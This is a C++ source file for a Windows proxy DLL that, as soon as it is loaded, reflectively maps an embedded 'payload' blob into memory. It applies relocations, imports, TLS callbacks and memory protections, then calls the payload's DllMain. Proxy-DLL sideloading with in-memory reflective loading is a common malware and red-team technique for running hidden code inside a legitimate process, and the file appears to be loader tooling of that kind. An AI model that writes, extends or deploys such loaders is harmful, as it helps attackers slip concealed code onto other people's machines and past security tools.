#include <Windows.h>

#include <rl/rl_loader.h>
#include <rl/rl_tls.h>

#include "proxy_lib.hpp"
#include "proxy_log.hpp"

// --------- estado global do payload refletido ----------
static RL_IMAGE     g_img;
static RL_TLS_STATE g_tls;
static INIT_ONCE    g_once = INIT_ONCE_STATIC_INIT;
static volatile void(*g_callback)(const RL_IMAGE&) = nullptr;
LONG volatile g_reflect_ready = 0;

static void MaybeInvokeLoadCallback() {
    if (g_reflect_ready && g_callback) {
        __try {
            g_callback(g_img);
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            LOGE("Exception occurred in proxy callback");
        }
    }
}

static BOOL CALLBACK InitOnceCb(PINIT_ONCE, PVOID, PVOID*){
    LOGI("InitializeReflectiveLoader()");
    RlZero(&g_img);

    NTSTATUS st = RlLoadKnownDll(PROXY_DLL_TARGET, &g_img);
    if (!NT_SUCCESS(st)) { LOGE("RlLoadKnownDllW failed 0x%08X", st); return FALSE; }

#if PROXY_LOG_LEVEL >= 5
    // debug: sentinela
    memset(g_reflect_blob, 0xCC, g_reflect_blob_size);
#endif

    st = RlMapImageAt(&g_img, &g_reflect_blob[0], g_reflect_blob_size);
    if (!NT_SUCCESS(st)) { LOGE("RlMapImageAt failed 0x%08X", st); return FALSE; }

    st = RlApplyRelocations(&g_img);
    if (!NT_SUCCESS(st)) { LOGE("Relocs failed 0x%08X", st); return FALSE; }

    st = RlBuildImportTable(&g_img);
    if (!NT_SUCCESS(st)) { LOGE("IAT failed 0x%08X", st); return FALSE; }

    st = RlBuildDelayImportTable(&g_img);
    if (!NT_SUCCESS(st)) { LOGE("Delay-IAT failed 0x%08X", st); return FALSE; }

    st = RlTlsDiscover(&g_img, &g_tls);
    if (!NT_SUCCESS(st)) { LOGE("TLS discover failed 0x%08X", st); return FALSE; }

    st = RlTlsProcessAttach(&g_img, &g_tls);
    if (!NT_SUCCESS(st)) { LOGE("TLS attach failed 0x%08X", st); return FALSE; }

    st = RlApplyFinalProtections(&g_img);
    if (!NT_SUCCESS(st)) { LOGE("Prot failed 0x%08X", st); return FALSE; }

    st = RlRegisterUnwindInfo(&g_img);
    if (!NT_SUCCESS(st)) { LOGE("Unwind reg failed 0x%08X", st); return FALSE; }

    st = RlCallDllMain(&g_img, DLL_PROCESS_ATTACH);
    if (!NT_SUCCESS(st)) { LOGE("Payload DllMain attach failed 0x%08X", st); return FALSE; }

    InterlockedExchange(&g_reflect_ready, 1);
    LOGI("InitializeReflectiveLoader() OK");
    return TRUE;
}

// inicialização eager ou lazy
static void EnsureInitialized(){
#ifdef PROXY_INIT_LAZY
    InitOnceExecuteOnce(&g_once, InitOnceCb, nullptr, nullptr);
#else
    static bool once = [](){ InitOnceExecuteOnce(&g_once, InitOnceCb, nullptr, nullptr); return true; }();
    (void)once;
#endif
    MaybeInvokeLoadCallback();
}

#ifdef PROXY_LOG_TO_CONSOLE
static void InitConsole(){
    AllocConsole();
    FILE* fp=nullptr;
    freopen_s(&fp, "CONOUT$", "w", stdout);
    freopen_s(&fp, "CONOUT$", "w", stderr);
    freopen_s(&fp, "CONIN$",  "r", stdin);
    LOGI("Console initialized");
}
#endif

BOOL WINAPI DllMain(HINSTANCE, DWORD reason, LPVOID) {
    switch (reason) {
    case DLL_PROCESS_ATTACH:
        proxy_log_init();
#ifdef PROXY_LOG_TO_CONSOLE
        InitConsole();
#endif
#ifndef PROXY_INIT_LAZY
        EnsureInitialized();
#endif
        LOGI("PROCESS_ATTACH");
        break;

    case DLL_THREAD_ATTACH:
        if (g_reflect_ready) { (void)RlTlsInvokeCallbacks(&g_img, DLL_THREAD_ATTACH); LOGT("THREAD_ATTACH"); }
        break;

    case DLL_THREAD_DETACH:
        if (g_reflect_ready) { (void)RlTlsInvokeCallbacks(&g_img, DLL_THREAD_DETACH); LOGT("THREAD_DETACH"); }
        break;

    case DLL_PROCESS_DETACH:
        LOGI("PROCESS_DETACH");
        if (g_reflect_ready) {
            (void)RlCallDllMain(&g_img, DLL_PROCESS_DETACH);
            (void)RlUnregisterUnwindInfo(&g_img);
            (void)RlTlsProcessDetach(&g_img, &g_tls);
            RlFreeLoadedImage(&g_img);
            InterlockedExchange(&g_reflect_ready, 0);
        }
        break;
    }
    return TRUE;
}

void RegisterProxyCallback(void(*callback)(const RL_IMAGE&)) {
    InterlockedExchangePointer(reinterpret_cast<PVOID*>(&g_callback), reinterpret_cast<PVOID>(callback));
    MaybeInvokeLoadCallback();
}

extern "C" void __rl_init_once() {
    // Initialize the reflective loader
    EnsureInitialized();
}
